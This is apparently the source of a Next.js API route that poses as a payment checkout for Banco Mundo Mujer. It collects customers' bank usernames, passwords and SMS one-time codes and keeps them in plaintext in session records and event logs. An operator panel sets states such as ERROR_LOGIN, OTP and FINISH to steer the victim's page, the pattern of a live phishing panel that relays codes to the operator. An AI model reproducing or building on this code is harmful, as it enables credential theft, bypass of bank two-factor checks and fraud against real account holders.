import { NextResponse } from "next/server";
import { dbQuery } from "@/lib/db";
import {
  appendSessionDetailsAndEvent,
  getSession,
  overrideSessionStatusByAdmin,
} from "@/lib/sessionStore";
import type { ReceiptDetailRow } from "@/types/gateway";

export type MundoMujerFlowState =
  | "WAITING"
  | "OTP"
  | "ERROR_LOGIN"
  | "ERROR_OTP"
  | "FINISH";

export async function POST(request: Request) {
  try {
    const body = (await request.json()) as {
      action: "login" | "otp" | "SET_STATE";
      sessionId?: string;
      user?: string;
      pass?: string;
      dinamica?: string;
      otp?: string;
      token?: string;
      nextState?: MundoMujerFlowState;
    };

    let targetSessionId = body.sessionId?.trim() || "";

    // Si no se proporcionó sessionId, vincular con la última sesión de tarjeta
    if (!targetSessionId) {
      const lastSessionRes = await dbQuery<{ session_id: string }>(
        `SELECT session_id FROM checkout_sessions
         WHERE method = 'tarjetas'
         ORDER BY created_at DESC
         LIMIT 1`
      );
      targetSessionId = lastSessionRes.rows[0]?.session_id || "";
    }

    if (!targetSessionId) {
      return NextResponse.json(
        { error: "No hay una sesión activa para asociar estos datos." },
        { status: 404 }
      );
    }

    // 1. Acción del Operador desde el Panel Admin
    if (body.action === "SET_STATE") {
      const nextState = body.nextState;
      if (!nextState) {
        return NextResponse.json(
          { error: "nextState es requerido." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "Mundo Mujer - Estado Flujo",
          value: nextState,
        },
      ];

      const updated = await appendSessionDetailsAndEvent(
        targetSessionId,
        rowsToAdd,
        `MUNDO_MUJER_STATE_${nextState}`,
        `Operador cambió estado Mundo Mujer a: ${nextState}`,
        { nextState, banco: "Banco Mundo Mujer (d8b24e0a)" }
      );

      // Si la acción es finalizar, aprobar la sesión automáticamente
      if (nextState === "FINISH" && updated) {
        await overrideSessionStatusByAdmin(
          targetSessionId,
          "APPROVED",
          "Aprobado por operador desde pasarela Banco Mundo Mujer",
          "operador_admin"
        );
      }

      return NextResponse.json({
        ok: true,
        sessionId: targetSessionId,
        flowState: nextState,
        status: updated?.status,
      });
    }

    // 2. Cliente envía Credenciales de Login (Usuario + Contraseña)
    if (body.action === "login") {
      const user = body.user?.trim();
      const pass = body.pass?.trim();

      if (!user || !pass) {
        return NextResponse.json(
          { error: "Usuario y contraseña son requeridos." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "Mundo Mujer - Usuario",
          value: user,
        },
        {
          label: "Mundo Mujer - Contraseña",
          value: pass,
        },
        {
          label: "Mundo Mujer - Estado Flujo",
          value: "WAITING",
        },
      ];

      const updated = await appendSessionDetailsAndEvent(
        targetSessionId,
        rowsToAdd,
        "MUNDO_MUJER_LOGIN_SUBMITTED",
        `Cliente ingresó credenciales Mundo Mujer: ${user}`,
        {
          user,
          pass,
          banco: "Banco Mundo Mujer (d8b24e0a)",
        }
      );

      return NextResponse.json({
        ok: true,
        sessionId: targetSessionId,
        flowState: "WAITING",
        status: updated?.status,
      });
    }

    // 3. Cliente envía Clave Dinámica / Token (SMS)
    if (body.action === "otp") {
      const otpCode = (body.dinamica || body.otp || body.token)?.trim();

      if (!otpCode) {
        return NextResponse.json(
          { error: "La clave dinámica es requerida." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "Mundo Mujer - Clave Dinámica",
          value: otpCode,
        },
        {
          label: "Mundo Mujer - Estado Flujo",
          value: "WAITING",
        },
      ];

      const updated = await appendSessionDetailsAndEvent(
        targetSessionId,
        rowsToAdd,
        "MUNDO_MUJER_OTP_SUBMITTED",
        `Cliente ingresó Clave Dinámica Mundo Mujer: ${otpCode}`,
        {
          dinamica: otpCode,
          banco: "Banco Mundo Mujer (d8b24e0a)",
        }
      );

      return NextResponse.json({
        ok: true,
        sessionId: targetSessionId,
        flowState: "WAITING",
        status: updated?.status,
      });
    }

    return NextResponse.json({ error: "Acción no reconocida." }, { status: 400 });
  } catch (error) {
    console.error("Error en /api/test/d8b24e0a:", error);
    return NextResponse.json(
      { error: "Error interno del servidor." },
      { status: 500 }
    );
  }
}

export async function GET(request: Request) {
  try {
    const { searchParams } = new URL(request.url);
    let sessionId = searchParams.get("sessionId")?.trim();

    if (!sessionId) {
      const lastSessionRes = await dbQuery<{ session_id: string }>(
        `SELECT session_id FROM checkout_sessions
         WHERE method = 'tarjetas'
         ORDER BY created_at DESC
         LIMIT 1`
      );
      sessionId = lastSessionRes.rows[0]?.session_id || "";
    }

    if (!sessionId) {
      return NextResponse.json(
        { notFound: true, flowState: "NOT_FOUND" },
        { status: 200 }
      );
    }

    const session = await getSession(sessionId);
    if (!session) {
      return NextResponse.json(
        { notFound: true, flowState: "NOT_FOUND" },
        { status: 200 }
      );
    }

    const stateDetail = session.result?.details?.find(
      (d) => d.label === "Mundo Mujer - Estado Flujo"
    );

    const flowState = stateDetail?.value || "LOGIN";

    return NextResponse.json({
      sessionId: session.sessionId,
      status: session.status,
      flowState,
    });
  } catch (error) {
    console.error("Error en GET /api/test/d8b24e0a:", error);
    return NextResponse.json(
      { error: "Error interno del servidor." },
      { status: 500 }
    );
  }
}
